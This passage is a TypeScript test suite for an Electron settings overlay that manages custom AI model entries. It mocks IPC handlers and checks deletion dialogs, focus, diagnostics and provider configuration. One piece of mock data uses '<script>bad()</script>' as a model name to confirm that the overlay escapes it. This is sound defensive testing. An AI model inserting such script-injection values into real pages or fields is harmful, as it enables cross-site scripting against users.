import { afterEach, describe, expect, it, vi } from 'vitest';
import { runInContext } from 'node:vm';
import { JSDOM } from 'jsdom';
import { buildPreloadSource } from '../../cli/build/bundle-overlay.mjs';
import {
  ADAPTIVE_ANTHROPIC_PATTERN as KERNEL_ADAPTIVE_ANTHROPIC_PATTERN,
  NO_THINK_PREFIX_PATTERN as KERNEL_NO_THINK_PREFIX_PATTERN,
} from '@custgrav/kernel';
import * as overlayTypes from '../src/overlay/types';
import { formatUiMessage, isUiError, isUiMessage } from '../src/overlay/i18n';

vi.mock('electron', () => ({ ipcRenderer: { invoke: vi.fn() } }));

const preload = buildPreloadSource();
const model = {
  name: 'models/primary',
  displayName: 'Primary',
  provider: 'openai',
  apiFormat: 'openai',
  apiUrl: 'https://provider.example/v1',
  apiKey: '********',
  externalModelName: 'model-a',
  customHeaders: { 'X-Workspace': '********' },
  enabled: true,
};
const presets = [
  { id: 'openai', label: 'OpenAI', defaultUrl: 'https://provider.example/v1', apiFormat: 'openai', keyRequired: true },
  { id: 'ollama', label: 'Ollama', defaultUrl: 'http://127.0.0.1:11434/v1', apiFormat: 'openai', keyRequired: false },
  {
    id: 'workers-ai',
    label: 'Cloudflare Workers AI',
    defaultUrl: 'https://api.cloudflare.com/client/v4/accounts/ACCOUNT_ID/ai/v1/chat/completions',
    apiFormat: 'openai',
    keyRequired: true,
  },
  {
    id: 'google-cloudcode',
    label: 'Google Cloud Code accounts',
    defaultUrl: 'https://daily-cloudcode-pa.googleapis.com',
    apiFormat: 'google',
    keyRequired: false,
  },
];
const openWindows: JSDOM[] = [];
afterEach(() => {
  for (const dom of openWindows.splice(0)) {
    dom.window.dispatchEvent(new dom.window.Event('pagehide'));
    dom.window.close();
  }
});
const settle = () => new Promise<void>((done) => setImmediate(done));
const hoverPickerRow = async (
  dom: JSDOM,
  row: HTMLElement,
  opts: { expectOpen?: boolean; waitMs?: number } = {},
): Promise<HTMLElement | null> => {
  row.dispatchEvent(new dom.window.MouseEvent('mouseenter', { bubbles: true }));
  if (opts.expectOpen === false) {
    await new Promise<void>((done) => setTimeout(done, opts.waitMs ?? 120));
    return dom.window.document.querySelector<HTMLElement>('.agy-reasoning-panel');
  }
  await vi.waitFor(
    () => {
      if (row.dataset.agyEffortOpen !== 'true') {
        throw new Error('Waiting for effort panel to open after 100ms hover-intent delay');
      }
    },
    { timeout: 500, interval: 10 },
  );
  return dom.window.document.querySelector<HTMLElement>('.agy-reasoning-panel');
};

async function fixture(
  html = '<section id="settings"><h2>Models &amp; Usage</h2></section>',
  initialModels: Record<string, unknown>[] = [model],
  url = 'http://127.0.0.1:54321/settings',
  beforeLoad?: (ctx: {
    dom: JSDOM;
    setHandler: (channel: string, fn: (...args: unknown[]) => unknown) => void;
    getModels: () => Record<string, unknown>[];
  }) => void,
) {
  const dom = new JSDOM(`<!doctype html><html><head></head><body>${html}</body></html>`, {
    url,
    runScripts: 'outside-only',
    pretendToBeVisual: true,
  });
  openWindows.push(dom);
  await new Promise<void>((done) => dom.window.addEventListener('DOMContentLoaded', () => done(), { once: true }));
  let models = structuredClone(initialModels);
  const handlers: Record<string, (...args: any[]) => unknown> = {
    'storage:get-custom-models': () => structuredClone(models),
    'storage:get-provider-presets': () => presets,
    'storage:save-custom-model': (entry) => {
      const index = models.findIndex(
        (value) => value.name === (entry.copyFrom ? entry.name : entry.originalName || entry.name),
      );
      if (index < 0) models.push(structuredClone(entry));
      else models[index] = structuredClone(entry);
      return { success: true };
    },
    'storage:set-model-reasoning-effort': (target, effort) => {
      const entry = models.find((value) => value.name === target?.name);
      if (!entry) return { success: false, error: 'Model not found' };
      if (effort) entry.reasoningEffort = effort;
      else delete entry.reasoningEffort;
      return { success: true };
    },
    'storage:check-upstream-update': () => ({
      success: true,
      repo: 'Thanhh2615/CustGrav',
      branch: 'main',
      currentVersion: '2.0.1',
      currentCommit: '0c5a962',
      latestCommit: '0c5a962',
      latestCommitFull: '0c5a962000000000000000000000000000000000',
      latestMessage: 'Merge pull request #83',
      latestDate: '2026-11-30T20:56:38Z',
      commitUrl: 'https://github.com/Thanhh2615/CustGrav/commit/0c5a962000000000000000000000000000000000',
      compareUrl: 'https://github.com/Thanhh2615/CustGrav/compare/0c5a962...main',
      upToDate: true,
    }),
    'storage:apply-upstream-update': () => ({
      success: false,
      error: 'Local checkout has uncommitted changes.',
      updateCommand: 'git pull --ff-only && npm run build && custgrav up',
    }),
    'storage:open-upstream-url': () => ({ success: true }),
    'storage:delete-custom-model': (name) => {
      models = models.filter((entry) => entry.name !== name);
      return { success: true };
    },
    'storage:test-model-connection': () => ({
      success: true,
      message: 'Model listing verified. Generation was not tested.',
    }),
    'storage:test-model-generation': () => ({ success: true, message: 'Generation succeeded (HTTP 200, 12 ms).' }),
    'storage:test-model-tools': () => ({
      success: true,
      status: 200,
      toolCalled: true,
      toolName: 'ping_check',
      roundTripVerified: true,
      latencyMs: 34,
      message: 'Tool calling verified (ping_check + round-trip OK, 34 ms).',
    }),
    'storage:create-effort-variants': () => ({ success: true, count: 3 }),
    'storage:get-diagnostics': () => ({
      success: true,
      active: 0,
      capacity: 200,
      summary: { requests: 1, succeeded: 1, failed: 0, cancelled: 0, measuredRequests: 0 },
      recentModels: ['models/primary'],
      requests: [
        {
          id: 'test',
          timestamp: Date.now(),
          model: '<script>bad()</script>',
          provider: 'openai',
          outcome: 'succeeded',
          status: 200,
          latencyMs: 12,
          stream: false,
          kind: 'request',
        },
      ],
    }),
    'storage:clear-diagnostics': () => ({ success: true }),
    'storage:reset-circuits': () => ({ success: true, reset: 2, circuits: { tracked: 0, open: 0, probing: 0 } }),
    'storage:discover-models': () => ({
      success: true,
      models: [
        { id: 'model-b', displayName: 'Second model' },
        { id: 'model-c', displayName: '<script>bad()</script>' },
      ],
    }),
    'storage:discover-local': () => ({
      success: true,
      servers: [{ provider: 'ollama', apiUrl: 'http://127.0.0.1:11434/v1', models: [{ id: 'local-model' }] }],
    }),
    'storage:export-custom-models': () => ({
      version: 1,
      models: [{ name: 'models/primary', provider: 'openai', apiUrl: model.apiUrl, externalModelName: 'model-a' }],
    }),
    'storage:import-custom-models': () => ({ success: true, count: 2 }),
    'storage:get-gateway': () => ({
      url: 'https://gateway.example',
      token: '********',
      dashboardUrl: 'https://dashboard.example',
    }),
    'storage:save-gateway': () => ({ success: true }),
    'storage:test-gateway': () => ({ success: true, message: 'Gateway authenticated; 2 aliases available' }),
    'storage:import-gateway-models': () => ({ success: true, count: 2 }),
    'storage:sync-gateway-models': () => ({
      success: true,
      status: 'skipped',
      added: 0,
      updated: 0,
      removed: 0,
      skippedCollisions: 0,
      count: 0,
      changed: false,
      reason: 'disabled',
    }),
    'storage:open-gateway-dashboard': () => ({ success: true }),
    'storage:google-login': (input) => ({
      success: true,
      account: {
        id: 'pending-account',
        label: 'New account',
        clientId: 'desktop.apps.googleusercontent.com',
        refreshToken: '********',
        accessToken: '********',
        expiresAt: 2000000000000,
        authMode: input.authMode,
        ...(input.authMode === 'antigravity'
          ? { project: 'prepared-project', cloudCodeEndpoint: 'https://cloudcode-pa.googleapis.com' }
          : {}),
      },
    }),
    'storage:google-login-cancel': () => ({ success: true }),
    'storage:google-test-account': () => ({ success: true, message: 'Quota checked', quota: { remaining: 75 } }),
    'storage:google-account-prepare': (input) => ({
      success: true,
      account: {
        ...(input.account ||
          (models.find((entry) => entry.name === input.modelName)?.googleAccounts as { id: string }[])?.find(
            (account) => account.id === input.accountId,
          )),
        project: 'prepared-project',
        cloudCodeEndpoint: 'https://cloudcode-pa.googleapis.com',
      },
    }),
    'storage:google-pool-status': () => ({ success: true, accounts: [{ id: 'saved-account', inFlight: 0 }] }),
    'storage:google-link-account': () => ({ success: true }),
    'storage:google-select-account': ({ modelName, accountId }) => {
      const entry = models.find((model) => model.name === modelName)!;
      const pool = { ...((entry.googlePool as Record<string, unknown>) || {}) };
      if (accountId) pool.preferredAccountId = accountId;
      else delete pool.preferredAccountId;
      entry.googlePool = pool;
      return { success: true };
    },
    'storage:google-remove-account': ({ modelName, accountId }) => {
      const entry = models.find((model) => model.name === modelName)!;
      const accounts = (entry.googleAccounts as { id: string; enabled?: boolean }[]).filter(
        (account) => account.id !== accountId,
      );
      entry.googleAccounts = accounts;
      if (!accounts.some((account) => account.enabled !== false)) entry.enabled = false;
      const pool = entry.googlePool as { preferredAccountId?: string } | undefined;
      if (pool?.preferredAccountId === accountId) delete pool.preferredAccountId;
      return { success: true };
    },
    'storage:restart-runtime': () => ({
      success: true,
      mode: 'proxy-reload',
      resetCircuits: 0,
      message: 'Proxy runtime and model catalog reloaded.',
    }),
  };
  const invoke = vi.fn(async (channel: string, ...args: unknown[]) => {
    if (!handlers[channel]) throw new Error(`Unexpected IPC: ${channel}`);
    return handlers[channel](...args);
  });
  const vendorStorage = Object.freeze({ getItems: vi.fn(), updateItems: vi.fn() });
  const context = dom.getInternalVMContext();
  Object.assign(context, {
    exports: {},
    require: (id: string) => {
      if (id !== 'electron') throw new Error(`Sandbox dependency: ${id}`);
      return { ipcRenderer: { invoke } };
    },
    Response,
    Request,
  });
  const nativeFetch = vi.fn(
    async () => new Response('{"models":{}}', { headers: { 'content-type': 'application/json' } }),
  );
  Object.assign(dom.window, {
    nativeStorage: vendorStorage,
    fetch: nativeFetch,
    confirm: vi.fn(() => {
      throw new Error('Blocking native confirmation dialogs must not be used.');
    }),
  });
  beforeLoad?.({
    dom,
    setHandler: (channel, fn) => {
      handlers[channel] = fn;
    },
    getModels: () => models,
  });
  runInContext(preload, context);
  dom.window.dispatchEvent(new dom.window.Event('DOMContentLoaded'));
  await settle();
  const document = dom.window.document;
  function input(id: string, value?: string): HTMLInputElement {
    const node = document.getElementById(id) as HTMLInputElement;
    expect(node, `Missing #${id}`).toBeTruthy();
    if (value !== undefined) node.value = value;
    return node;
  }
  async function click(label: string, within: Element | Document = document) {
    const node = Array.from(within.querySelectorAll<HTMLButtonElement>('button')).find(
      (value) => value.textContent === label,
    );
    expect(node, `Missing button ${label}`).toBeTruthy();
    node!.click();
    await settle();
  }
  return { dom, document, invoke, handlers, input, click, vendorStorage, nativeFetch, getModels: () => models };
}

describe('custom model settings in the preserved vendor preload', () => {
  it.each(['Cancel', 'Escape', 'Close'])('cancels model deletion with %s without changing storage', async (action) => {
    const f = await fixture();
    const deleteButton = [...f.document.querySelectorAll<HTMLButtonElement>('button')].find(
      (node) => node.textContent === 'Delete',
    )!;
    deleteButton.focus();
    await f.click('Delete');
    const dialog = f.document.querySelector<HTMLElement>('[role="dialog"]')!;
    expect(dialog.getAttribute('aria-modal')).toBe('true');
    expect(dialog.textContent).toContain('Delete “Primary”?');
    expect(f.invoke).not.toHaveBeenCalledWith('storage:delete-custom-model', model.name);
    if (action === 'Escape')
      dialog.dispatchEvent(new f.dom.window.KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
    else await f.click(action, dialog);
    expect(f.document.getElementById('agy-modal-overlay')).toBeNull();
    expect(f.document.activeElement).toBe(deleteButton);
    expect(deleteButton.disabled).toBe(false);
    expect(f.invoke).not.toHaveBeenCalledWith('storage:delete-custom-model', model.name);
    expect(f.getModels()).toHaveLength(1);
    expect(f.dom.window.confirm).not.toHaveBeenCalled();
  });

  it('deletes through an in-app dialog and keeps Add model and the native prompt focusable', async () => {
    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2><button id="native-refresh">Refresh</button></section><textarea id="native-prompt"></textarea>',
    );
    const refresh = vi.fn(() => expect(f.document.getElementById('agy-modal-overlay')).toBeNull());
    f.document.getElementById('native-refresh')!.addEventListener('click', refresh);
    await f.click('Delete');
    await f.click('Delete model', f.document.querySelector('[role="dialog"]')!);
    expect(f.invoke.mock.calls.filter(([channel]) => channel === 'storage:delete-custom-model')).toEqual([
      ['storage:delete-custom-model', model.name],
    ]);
    expect(f.getModels()).toHaveLength(0);
    expect(f.document.getElementById('agy-modal-overlay')).toBeNull();
    expect(f.document.activeElement).toBe(f.document.getElementById('agy-add-model'));
    expect(refresh).toHaveBeenCalledOnce();
    await f.click('Add model');
    const provider = f.input('agy-provider', 'ollama');
    provider.focus();
    provider.dispatchEvent(new f.dom.window.Event('change'));
    expect(f.document.activeElement).toBe(provider);
    const modelId = f.input('agy-model-id', 'replacement-model');
    modelId.focus();
    expect(f.document.activeElement).toBe(modelId);
    expect(modelId.disabled).toBe(false);
    expect(f.input('agy-api-url').value).toBe('http://127.0.0.1:11434/v1');
    await f.click('Close', f.document.querySelector('[role="dialog"]')!);
    const prompt = f.document.getElementById('native-prompt') as HTMLTextAreaElement;
    prompt.focus();
    prompt.value = 'The prompt is still available';
    expect(f.document.activeElement).toBe(prompt);
    expect(f.document.getElementById('agy-modal-overlay')).toBeNull();
    expect(f.dom.window.confirm).not.toHaveBeenCalled();
  });

  it('keeps a failed deletion visible and allows a retry', async () => {
    const f = await fixture();
    const remove = f.handlers['storage:delete-custom-model'];
    f.handlers['storage:delete-custom-model'] = () => ({ success: false, error: 'Could not write model settings.' });
    await f.click('Delete');
    const dialog = f.document.querySelector('[role="dialog"]')!;
    await f.click('Delete model', dialog);
    expect(dialog.querySelector('[role="status"]')!.textContent).toBe('Could not write model settings.');
    expect(f.getModels()).toHaveLength(1);
    expect([...dialog.querySelectorAll('button')].every((node) => !node.disabled)).toBe(true);
    f.handlers['storage:delete-custom-model'] = remove;
    await f.click('Delete model', dialog);
    expect(f.getModels()).toHaveLength(0);
    expect(f.document.getElementById('agy-modal-overlay')).toBeNull();
  });

  it('preserves document and nested scroll when deleting and focuses the adjacent surviving row without scrolling', async () => {
    const f = await fixture(
      '<div id="nested" style="overflow:auto"><section id="settings"><h2>Models &amp; Usage</h2></section></div>',
      [model, { ...model, name: 'models/next', displayName: 'Next' }],
    );
    const nested = f.document.getElementById('nested')!;
    const documentScroll = f.document.documentElement;
    nested.scrollTop = 640;
    nested.scrollLeft = 40;
    documentScroll.scrollTop = 120;
    const content = f.document.getElementById('agy-custom-models-content')!;
    const replace = content.replaceChildren.bind(content);
    const replacements: number[] = [];
    vi.spyOn(content, 'replaceChildren').mockImplementation((...nodes) => {
      replace(...nodes);
      replacements.push(content.childElementCount);
      // Simulate a browser clamping the scroll while its content is replaced.
      nested.scrollTop = 0;
      nested.scrollLeft = 0;
      documentScroll.scrollTop = 0;
    });
    const focus = vi.spyOn(f.dom.window.HTMLElement.prototype, 'focus');
    const firstRow = content.querySelector<HTMLElement>('[data-model-name="models/primary"]')!;
    await f.click('Delete', firstRow);
    await f.click('Delete model', f.document.querySelector('[role="dialog"]')!);
    expect(replacements).toEqual([1]);
    expect(nested.scrollTop).toBe(640);
    expect(nested.scrollLeft).toBe(40);
    expect(documentScroll.scrollTop).toBe(120);
    const active = f.document.activeElement as HTMLElement;
    expect(active.closest<HTMLElement>('[data-model-name]')?.dataset.modelName).toBe('models/next');
    expect(active.textContent).toBe('Delete');
    expect(focus.mock.calls.at(-1)).toEqual([{ preventScroll: true }]);
  });

  it('restores cancel and final deletion focus without scrolling the page', async () => {
    const f = await fixture();
    const removeButton = [...f.document.querySelectorAll<HTMLButtonElement>('button')].find(
      (node) => node.textContent === 'Delete',
    )!;
    removeButton.focus();
    const restoreFocus = vi.spyOn(removeButton, 'focus');
    await f.click('Delete');
    await f.click('Cancel', f.document.querySelector('[role="dialog"]')!);
    expect(restoreFocus).toHaveBeenCalledWith({ preventScroll: true });
    const add = f.document.getElementById('agy-add-model')!;
    const addFocus = vi.spyOn(add, 'focus');
    await f.click('Delete');
    await f.click('Delete model', f.document.querySelector('[role="dialog"]')!);
    expect(addFocus).toHaveBeenCalledWith({ preventScroll: true });
  });

  it('does not steal focus if the user moves to the native prompt while the model list refreshes', async () => {
    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section><textarea id="native-prompt"></textarea>',
    );
    const read = f.handlers['storage:get-custom-models'];
    let finish!: () => void;
    f.handlers['storage:get-custom-models'] = () =>
      new Promise((resolve) => {
        finish = () => resolve(read());
      });
    await f.click('Delete');
    await f.click('Delete model', f.document.querySelector('[role="dialog"]')!);
    const prompt = f.document.getElementById('native-prompt')!;
    prompt.focus();
    finish();
    await settle();
    expect(f.getModels()).toHaveLength(0);
    expect(f.document.activeElement).toBe(prompt);
  });

  it('does not close a new dialog when a previously confirmed deletion finishes', async () => {
    const f = await fixture();
    const remove = f.handlers['storage:delete-custom-model'];
    let finish!: () => void;
    f.handlers['storage:delete-custom-model'] = (name) =>
      new Promise((resolve) => {
        finish = () => resolve(remove(name));
      });
    await f.click('Delete');
    await f.click('Delete model', f.document.querySelector('[role="dialog"]')!);
    await f.click('Close', f.document.querySelector('[role="dialog"]')!);
    await f.click('Add model');
    const input = f.input('agy-model-id', 'new-model');
    input.focus();
    finish();
    await settle();
    expect(f.getModels()).toHaveLength(0);
    expect(f.document.getElementById('agy-modal-title')!.textContent).toBe('Add custom model');
    expect(f.document.activeElement).toBe(input);
    expect(input.value).toBe('new-model');
    await f.click('Close', f.document.querySelector('[role="dialog"]')!);
    expect(f.document.getElementById('agy-modal-overlay')).toBeNull();
  });

  it('explains when a model has no available native picker identity', async () => {
    const f = await fixture(undefined, [{ ...model, nativePickerAvailable: false }]);
    expect(f.document.getElementById('agy-custom-models-content')!.textContent).toContain(
      'Not currently available in the native model picker',
    );
    expect(f.document.getElementById('agy-custom-models-content')!.textContent).toContain(
      'Direct API access remains available',
    );
  });

  it('shows diagnostics with unknown usage and escapes model names in filtered history and export', async () => {
    const f = await fixture();
    await f.click('Diagnostics');
    expect(f.document.getElementById('agy-diagnostics-summary')!.textContent).toContain('Token usage: unknown');
    expect(f.document.getElementById('agy-diagnostics-requests')!.textContent).toContain('<script>bad()</script>');
    expect(f.document.querySelector('#agy-modal-overlay script')).toBeNull();
    const search = f.input('agy-diagnostics-search', 'missing');
    search.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    expect(f.document.getElementById('agy-diagnostics-requests')!.textContent).toContain('No matching requests');
    await f.click('Export diagnostics');
    expect((f.document.getElementById('agy-diagnostics-export') as HTMLTextAreaElement).value).toContain(
      '"capacity": 200',
    );
    await f.click('Clear diagnostic history');
    expect(f.invoke).not.toHaveBeenCalledWith('storage:clear-diagnostics');
    await f.click('Clear history');
    expect(f.invoke).toHaveBeenCalledWith('storage:clear-diagnostics');
  });

  it('runs generation inline with hover tooltip warning without opening a modal', async () => {
    const f = await fixture();
    const row = f.document.querySelector<HTMLElement>('#agy-custom-models-content [data-model-name="models/primary"]')!;
    const testGenBtn = Array.from(row.querySelectorAll<HTMLButtonElement>('button')).find(
      (btn) => btn.textContent === 'Test generation',
    )!;
    expect(testGenBtn.dataset.agyTooltip).toContain('may charge');
    expect(testGenBtn.getAttribute('title')).toBeNull();

    testGenBtn.dispatchEvent(new f.dom.window.MouseEvent('mouseenter', { bubbles: true }));
    await settle();
    const tooltip = f.document.getElementById('agy-ui-tooltip')!;
    expect(tooltip.hidden).toBe(false);
    expect(tooltip.textContent).toContain('may charge');

    testGenBtn.dispatchEvent(new f.dom.window.MouseEvent('mouseleave', { bubbles: true }));
    expect(tooltip.hidden).toBe(true);

    await f.click('Test generation', row);
    expect(f.document.getElementById('agy-modal-card')).toBeNull();
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:test-model-generation',
      expect.objectContaining({ name: model.name, apiKey: '********' }),
    );
    expect(row.querySelector('.agy-status')?.textContent).toContain('Generation succeeded');
  });

  it('creates reasoning variants inline with budget tooltip and no extra modal', async () => {
    const f = await fixture();
    const row = f.document.querySelector<HTMLElement>('#agy-custom-models-content [data-model-name="models/primary"]')!;
    const effortBtn = Array.from(row.querySelectorAll<HTMLButtonElement>('button')).find(
      (btn) => btn.textContent === 'Effort variants',
    )!;
    expect(effortBtn.dataset.agyTooltip).toContain('8,192');
    expect(f.invoke).not.toHaveBeenCalledWith('storage:create-effort-variants', model.name);

    await f.click('Effort variants', row);
    expect(f.document.getElementById('agy-modal-card')).toBeNull();
    expect(f.invoke).toHaveBeenCalledWith('storage:create-effort-variants', model.name);
    const updatedRow = f.document.querySelector<HTMLElement>(
      '#agy-custom-models-content [data-model-name="models/primary"]',
    )!;
    expect(updatedRow.querySelector('.agy-status')?.textContent).toContain('Created');
  });

  it('saves and clears compaction effort independently of normal reasoning settings', async () => {
    const f = await fixture(undefined, [{ ...model, reasoningEffort: 'xhigh', thinkingBudget: 8192 }]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-compaction-effort').value).toBe('');
    f.input('agy-compaction-effort', 'low');
    await f.click('Save model');
    expect(f.getModels()[0]).toMatchObject({
      reasoningEffort: 'xhigh',
      thinkingBudget: 8192,
      compactionReasoningEffort: 'low',
    });
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-compaction-effort').value).toBe('low');
    expect(f.input('agy-reasoning-effort').value).toBe('xhigh');
    expect(f.input('agy-thinking-budget').value).toBe('8192');
    f.input('agy-compaction-effort', 'none');
    await f.click('Save model');
    expect(f.getModels()[0]).toMatchObject({
      reasoningEffort: 'xhigh',
      thinkingBudget: 8192,
      compactionReasoningEffort: 'none',
    });
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-compaction-effort').value).toBe('none');
    f.input('agy-compaction-effort', '');
    await f.click('Save model');
    expect(f.getModels()[0]).toMatchObject({ reasoningEffort: 'xhigh', thinkingBudget: 8192 });
    expect(f.getModels()[0].compactionReasoningEffort).toBeUndefined();
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-compaction-effort').value).toBe('');
    expect(f.input('agy-reasoning-effort').value).toBe('xhigh');
    expect(f.input('agy-thinking-budget').value).toBe('8192');
  });

  it('defaults Orchestrator/Executor dropdown opt-in to off and round-trips nativeRoles', async () => {
    const f = await fixture(undefined, [model]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-native-roles').value).toBe('');

    f.input('agy-native-roles', 'orchestrator');
    await f.click('Save model');
    expect(f.getModels()[0].nativeRoles).toEqual(['orchestrator']);

    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-native-roles').value).toBe('orchestrator');
    f.input('agy-native-roles', 'orchestrator,executor');
    await f.click('Save model');
    expect(f.getModels()[0].nativeRoles).toEqual(['orchestrator', 'executor']);

    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-native-roles').value).toBe('orchestrator,executor');
    f.input('agy-native-roles', '');
    await f.click('Save model');
    expect(f.getModels()[0].nativeRoles).toBeUndefined();
  });

  it('round-trips the optional native compaction threshold without changing model limits or effort', async () => {
    const f = await fixture(undefined, [
      {
        ...model,
        contextWindow: 85000,
        maxOutputTokens: 8192,
        reasoningEffort: 'xhigh',
        compactionReasoningEffort: 'low',
      },
    ]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-compaction-threshold').value).toBe('');
    expect(f.input('agy-compaction-threshold').min).toBe('10');
    expect(f.input('agy-compaction-threshold').max).toBe('90');
    f.input('agy-compaction-threshold', '80');
    await f.click('Save model');
    expect(f.getModels()[0]).toMatchObject({
      compactionThresholdPercent: 80,
      contextWindow: 85000,
      maxOutputTokens: 8192,
      reasoningEffort: 'xhigh',
      compactionReasoningEffort: 'low',
    });
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-compaction-threshold').value).toBe('80');
    f.input('agy-compaction-threshold', '');
    await f.click('Save model');
    expect(f.getModels()[0].compactionThresholdPercent).toBeUndefined();
    expect(f.getModels()[0]).toMatchObject({
      contextWindow: 85000,
      maxOutputTokens: 8192,
      compactionReasoningEffort: 'low',
    });
  });

  it.each(['9', '91', '50.5'])('rejects out-of-range or fractional native compaction thresholds: %s', async (value) => {
    const f = await fixture(undefined, [{ ...model, contextWindow: 85000, maxOutputTokens: 8192 }]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    f.input('agy-compaction-threshold', value);
    await f.click('Save model');
    expect(f.invoke.mock.calls.filter(([channel]) => channel === 'storage:save-custom-model')).toHaveLength(0);
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toMatch(
      /IDE compaction threshold (?:must|cannot)/,
    );
  });

  it('requires the real context window before saving a native threshold', async () => {
    const f = await fixture();
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    f.input('agy-compaction-threshold', '80');
    await f.click('Save model');
    expect(f.invoke.mock.calls.filter(([channel]) => channel === 'storage:save-custom-model')).toHaveLength(0);
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain('Set the actual context window');
  });

  it('offers adaptive account selection without changing an existing strategy', async () => {
    const f = await fixture(undefined, [
      { ...model, provider: 'google-cloudcode', googlePool: { strategy: 'quota' }, googleAccounts: [] },
    ]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    const strategy = f.document.getElementById('agy-google-pool-strategy') as HTMLSelectElement;
    expect(strategy.value).toBe('quota');
    expect(Array.from(strategy.options).map((option) => option.value)).toContain('adaptive');
  });

  it('mounts under a div-based Models & Usage heading without a text Refresh button', async () => {
    const f = await fixture(
      '<nav><button><span>Models &amp; Usage</span></button></nav><main class="overflow-y-auto"><div id="settings"><div><span>Models &amp; Usage</span><button aria-label="Refresh quota"></button></div></div></main>',
    );
    expect(f.document.querySelector('#settings > #agy-custom-models-section')).toBeTruthy();
    expect(f.document.querySelector('nav #agy-custom-models-section')).toBeNull();
    expect((f.dom.window as unknown as { nativeStorage: unknown }).nativeStorage).toBe(f.vendorStorage);
    expect(f.document.querySelectorAll('#agy-custom-models-section')).toHaveLength(1);
  });

  it('reinjects after the settings pane is replaced at the same URL and ignores unrelated panes', async () => {
    const f = await fixture(
      '<section id="settings"><h2>MCP Servers</h2><div><div><button>Refresh</button></div></div></section>',
    );
    f.document.getElementById('settings')!.remove();
    f.document.body.innerHTML = '<nav><button>Models &amp; Usage</button></nav><section><h2>Appearance</h2></section>';
    await new Promise((done) => setTimeout(done, 200));
    expect(f.document.querySelector('#agy-custom-models-section')).toBeNull();
    f.document.body.innerHTML = '<section id="new-settings"><h2>Models &amp; Usage</h2></section>';
    await vi.waitFor(() => expect(f.document.querySelector('#new-settings #agy-custom-models-section')).toBeTruthy());
    expect(f.document.querySelectorAll('#agy-custom-models-section')).toHaveLength(1);
    expect(f.document.querySelectorAll('#agy-manager-style')).toHaveLength(1);
  });

  it('guides Cloudflare account setup and blocks test, discovery, and save until the URL is complete', async () => {
    const f = await fixture();
    await f.click('Add model');
    f.input('agy-provider', 'workers-ai').dispatchEvent(new f.dom.window.Event('change'));
    expect(f.input('agy-api-url').value).toContain('/accounts/ACCOUNT_ID/');
    const hint = [...f.document.querySelectorAll('p')].find((node) => node.textContent?.startsWith('Cloudflare:'))!;
    expect(hint.hidden).toBe(false);
    expect(hint.textContent).toContain('Workers AI API token template');
    f.input('agy-api-key', 'private-token');
    f.input('agy-model-id', '@cf/text-model');
    await f.click('Test connection');
    await f.click('Fetch provider models');
    await f.click('Save model');
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain('32-character Account ID');
    expect(
      f.invoke.mock.calls.some(([channel]) =>
        ['storage:test-model-connection', 'storage:discover-models', 'storage:save-custom-model'].includes(channel),
      ),
    ).toBe(false);
    f.input(
      'agy-api-url',
      'https://api.cloudflare.com/client/v4/accounts/0123456789abcdef0123456789abcdef/ai/v1/chat/completions',
    );
    await f.click('Test connection');
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain('Generation was not tested');
    await f.click('Save model');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:save-custom-model',
      expect.objectContaining({
        provider: 'workers-ai',
        apiFormat: 'openai',
        externalModelName: '@cf/text-model',
        apiKey: 'private-token',
      }),
    );
  });

  it.each([
    ['custom', { aUtHoRiZaTiOn: '********' }],
    ['custom', { 'X-Auth-Key': '********', 'X-Auth-Email': '********' }],
    ['workers-ai', { Authorization: '********' }],
    ['workers-ai', { 'X-Auth-Key': '********', 'X-Auth-Email': '********' }],
  ])('preserves existing Cloudflare header authentication for %s profiles', async (provider, customHeaders) => {
    const existing = {
      ...model,
      provider,
      apiKey: 'none',
      apiUrl: 'https://api.cloudflare.com/client/v4/accounts/0123456789abcdef0123456789abcdef/ai/v1/chat/completions',
      customHeaders,
      externalModelName: '@cf/text-model',
    };
    const f = await fixture(undefined, [existing]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-api-key').value).toBe('');
    await f.click('Test connection');
    await f.click('Fetch provider models');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:test-model-connection',
      expect.objectContaining({ provider, apiKey: 'none', customHeaders }),
    );
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:discover-models',
      expect.objectContaining({ provider, apiKey: 'none', customHeaders }),
    );
    await f.click('Save model');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:save-custom-model',
      expect.objectContaining({ provider, apiKey: 'none', customHeaders }),
    );
    expect(f.document.querySelector('[role="dialog"]')).toBeNull();
  });

  it('edits and renames while roundtripping masked credentials and advanced options', async () => {
    const f = await fixture();
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.input('agy-api-key').type).toBe('password');
    expect(f.input('agy-api-key').value).toBe('********');
    f.input('agy-model-name', 'models/renamed');
    f.input('agy-model-id', 'model-a-v2');
    f.input('agy-display-name', 'Updated model');
    f.input('agy-reasoning-effort', 'high');
    f.input('agy-thinking-budget', '2048');
    f.input('agy-max-output', '8192');
    f.input('agy-context-window', '128000');
    f.input('agy-timeout', '45000');
    f.input('agy-max-retries', '2');
    f.input('agy-vision', 'false');
    f.input('agy-raw-url', 'true');
